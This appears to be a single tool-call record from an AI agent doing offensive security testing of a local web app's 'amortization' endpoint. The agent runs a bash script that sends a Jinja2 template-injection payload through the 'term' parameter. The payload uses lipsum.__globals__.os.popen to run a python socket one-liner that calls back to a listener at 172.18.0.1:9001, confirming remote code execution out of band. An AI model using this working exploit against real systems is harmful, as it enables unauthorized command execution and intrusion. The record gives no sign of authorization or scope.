# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"先用本机同一条 python 命令自测监听可用, 再用同命令通过模板从容器发起回连, 对比日志","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"set -u\nU=http://127.0.0.1:33074/amortization\nL=/tmp/oob.log\n: \u003e $L\n# 1) 本机自测: 同样的 python 一行命令验证监听可用\npython3 -c 'import socket;s=socket.socket();s.settimeout(3);s.connect((\"172.18.0.1\",9001));s.send(b\"HOST-SELFTEST\\r\\n\");s.close()' || echo 'host selftest failed'\nsleep 0.5\necho '=== log after host selftest ==='\ncat $L\n# 2) 构造模板载荷(字面写入, 避免转义混乱)\ncat \u003e /tmp/pl.txt \u003c\u003c'EOF'\nlipsum.__globals__.os.popen(\"python3 -c 'import socket;s=socket.socket();s.settimeout(3);s.connect((\\\"172.18.0.1\\\",9001));s.send(b\\\"CONTAINER-OOB-17218001\\\");s.close()'\").read()|length\nEOF\necho \"payload_file=$(cat /tmp/pl.txt)\"\ncurl -s -o /tmp/oob2.html -w 'oob status=%{http_code} time=%{time_total}\\n' -G --data-urlencode 'term@/tmp/pl.txt' \"$U\"\necho \"data_rows=$(( $(grep -c '\u003ctr\u003e' /tmp/oob2.html || true) - 1 ))\"\nsleep 1\necho '=== log after container payload ==='\ncat $L","timeout":60},"identifier":"oob_selftest_and_container"}
```

